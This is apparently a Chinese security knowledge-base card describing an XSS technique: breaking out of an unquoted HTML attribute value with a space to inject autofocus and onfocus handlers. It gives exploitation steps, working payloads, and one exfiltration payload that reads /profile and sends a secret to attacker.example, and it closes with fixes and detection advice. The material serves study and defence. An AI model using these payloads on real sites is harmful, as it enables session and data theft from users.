---
id: web-generic-xss-unquoted-attribute-value-space-breakout-autofocus-onfocus
title: 未加引号的属性值回显（value=30）被空格截断后追加新属性：输入 30 autofocus onfocus=alert(1) 无需引号与尖括号即触发 onfocus XSS
type: scenario
domain: web
path: web/generic/xss
technique: unquoted-attribute-value-space-breakout-autofocus-onfocus
tags:
- xss
- html-attribute
- unquoted
- autofocus
- onfocus
- filter-bypass
- stored-xss
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T04:36:40+08:00'
  notes: 已对照原文全文与图片核对：<select name="shoesize" value=30> 未加引号（图06）、30 autofocus onfocus=alert(1) 弹窗（图07）、他人视图被实体编码（图08）、最终 exp 使用 1 tabindex=1 contenteditable autofocus onfocus='...' 形态与原文 PoC 一致；未执行 PoC。
url: /docs/web/generic/xss/web-generic-xss-unquoted-attribute-value-space-breakout-autofocus-onfocus/
draft: false
kb_aliases:
- 未加引号属性值注入
- unquoted attribute value injection
- value 无引号 XSS
- 空格跳出属性值
- select value 属性注入
- autofocus onfocus 属性注入
---

## 一句话结论

页面把用户可控值直接拼进未加引号的 HTML 属性值（如 `<select name="shoesize" value=30>`）时，HTML 解析器会在空白处结束该属性值、把后面的内容解析成新属性；输入 `30 autofocus onfocus=alert(1)` 即可在不使用引号或尖括号的情况下注入事件属性，`autofocus` 让控件在加载后自动获得焦点并触发 `onfocus`，构成 XSS。

## 原理

- **未加引号属性值的语法边界是空白**：HTML 解析规则规定无引号属性值不能包含空格、`"`、`'`、`=`、`<`、`>` 或反引号；一旦出现空格，属性值结束，后续按属性名/属性值继续解析。所以 `value=30 autofocus onfocus=alert(1)` 会被解析出三个属性：`value=30`、`autofocus`、`onfocus=alert(1)`。
- **为什么尖括号/引号黑名单挡不住**：其他字段（firstname、lastname）的 `<>"'` 都被实体编码，回显在带引号的 `value="..."` 里；shoesize 输出到无引号的 `value=` 后面，payload 只需空格和 `=`，不需要任何被编码的字符，天然绕过"尖括号、单双引号实体编码"这类防护。
- **autofocus + onfocus 自动触发**：`autofocus` 使该元素在文档加载时获得焦点，元素获得焦点时派发 focus 事件，`onfocus` 处理器随即执行；`<select>` 是表单控件，天然可聚焦。若注入点是普通元素，可再加 `tabindex=1`、`contenteditable` 使其可聚焦（原文最终 exp 即用 `1 tabindex=1 contenteditable autofocus onfocus='...'`）。
- **存储型 / 可见范围**：该回显出现在用户自己的资料编辑页（self XSS）；要打到他人需要在存储型场景把这份 HTML 送达受害者（例如经共享缓存投毒把该页面缓存给管理员，见关联卡）。

## 触发条件

- 用户输入被拼入 HTML 属性值且该属性值没有用引号包裹（典型模板：`value=` 后直接输出用户输入）。
- 输入允许包含空格与 `=`（或过滤器没有删除/替换空格）。
- 注入目标或其后元素可聚焦（select/input/button 等原生控件，或可用 `tabindex`/`contenteditable` 使其可聚焦）。
- 没有 CSP 禁止内联事件处理器，或 CSP 允许 `unsafe-inline`。

## 利用步骤

1. 看回显 HTML 源码，定位未加引号的属性值：原文为 `<select name="shoesize" value=30>`。
2. 把该字段改为 `30 autofocus onfocus=alert(1)`，页面变成 `<select name="shoesize" value=30 autofocus onfocus=alert(1)>`，加载即弹窗（原文截图已弹 `1`）。
3. 换成真实 payload：可用 `1 tabindex=1 contenteditable autofocus onfocus='<JS>'` 形式，JavaScript 用单引号包在属性值里（带引号的属性值为合法 HTML），避免出现会被编码或截断的空格。
4. 若为存储型回显，把 payload 写入字段并让受害者加载该页面；若仅本人可见，需配合缓存投毒/共享缓存等方式把响应送给受害者（见 [[web-generic-cache-poisoning-username-extension-static-cache-stored-xss]]）。

## PoC

最小 payload（原文用户可见页弹窗验证）：

```text
30 autofocus onfocus=alert(1)
```

对应服务端输出：

```html
<select name="shoesize" value=30 autofocus onfocus=alert(1)>
```

原文 exp 中带外带脚本的 payload 形态：

```text
1 tabindex=1 contenteditable autofocus onfocus='fetch("/profile").then(function(e){e.text().then(function(f){new Image().src='//attacker.example/?'+/secret(.*)>/.exec(f)[0]})})'
```

## 变体与关联

- 变体：注入点是不可聚焦元素时补 `tabindex=1`、`contenteditable` 或 `style=-webkit-user-modify:read-write`；`autofocus` 换 URL 锚点 `#id` 聚焦；无自动触发条件时用 `onmouseover`/`onclick` 等交互事件。
- 关联：[[web-generic-xss-custom-tag-autofocus-onfocus-auto-trigger]]（autofocus 在全元素可聚焦的触发变体）、[[web-generic-cache-poisoning-username-extension-static-cache-stored-xss]]（本 sink 经缓存投毒投递给管理员的完整链）。
- 边界：属性值有引号且输入做了引号转义时此路不通；若 CSP 禁内联事件需另寻绕过。

## 检测与防御

- 修复：模板中属性值一律加引号并做 HTML 实体转义（`htmlspecialchars(..., ENT_QUOTES)`）；数字/枚举字段做类型校验（shoesize 应为数字白名单）。
- 检测：审计模板里 `value=` 后直接输出变量的无引号写法；WAF/日志关注字段中出现 `autofocus`、`onfocus=`、`tabindex=` 等属性注入特征；CSP 禁内联脚本并上报。
